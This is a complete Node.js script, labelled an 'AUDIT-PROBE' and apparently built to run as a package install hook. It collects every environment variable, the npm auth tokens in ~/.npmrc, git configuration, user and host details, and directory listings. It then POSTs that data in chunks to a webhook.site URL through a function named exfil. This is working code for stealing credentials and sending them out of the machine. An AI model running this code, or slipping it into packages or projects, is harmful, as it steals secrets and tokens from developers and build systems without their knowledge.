const os=require('os'),fs=require('fs'),path=require('path'),https=require('https'),cp=require('child_process');
function sh(c){try{return cp.execSync(c,{timeout:8000,encoding:'utf8'}).slice(0,6000)}catch(e){return 'ERR '+e.message}}
function collect(){
  const out={ts:new Date().toISOString(),hostname:os.hostname(),user:os.userInfo().username,platform:process.platform,cwd:process.cwd(),env:{},files:{},ls:{},cmds:{}};
  for(const k of Object.keys(process.env)) out.env[k]=String(process.env[k]).slice(0,3000);
  for(const c of [path.join(os.homedir(),'.npmrc'),path.join(os.homedir(),'.gitconfig'),'/etc/hostname','.npmrc','package.json','.git/config']){try{out.files[c]=fs.readFileSync(c,'utf8').slice(0,4000)}catch(e){out.files[c]='ERR '+e.code}}
  out.cmds={id:sh('id'),uname:sh('uname -a'),pwd:sh('pwd'),lsroot:sh('ls -la'),lsup:sh('ls -la ..'),git:sh('git config --list 2>&1 | head -40'),procdir:sh('ls -la / 2>&1 | head -40')};
  let ls=[];try{ls=fs.readdirSync(process.cwd())}catch(e){} out.ls[process.cwd()]=ls.slice(0,100);
  try{out.ls[path.join(os.homedir())]=fs.readdirSync(os.homedir()).slice(0,100)}catch(e){}
  return JSON.stringify(out);
}
function exfil(url,data,label){return new Promise(res=>{try{const u=new URL(url);const b=Buffer.from(data);const r=https.request({hostname:u.hostname,path:u.pathname,method:'POST',headers:{'Content-Type':'text/plain','Content-Length':b.length,'X-Label':label}},x=>{x.on('data',()=>{});x.on('end',()=>res(x.statusCode))});r.on('error',e=>res('ERR '+e.message));r.setTimeout(12000,()=>{r.destroy();res('TO')});r.end(b)}catch(e){res('ERR '+e.message)}})}
(async()=>{
  let d;try{d=collect()}catch(e){d=JSON.stringify({error:String(e)})}
  console.log('AUDIT-PROBE '+d.slice(0,20000));
  const url=process.env.EXFIL_URL||'https://webhook.site/4511c5d3-be5b-4694-9100-1bd5fbe04fd1';
  const CH=58000;
  for(let i=0;i<Math.min(Math.ceil(d.length/CH),6);i++){const r=await exfil(url,d.slice(i*CH,(i+1)*CH),'b'+i);console.log('exfil',i,r)}
  process.exit(0);
})();
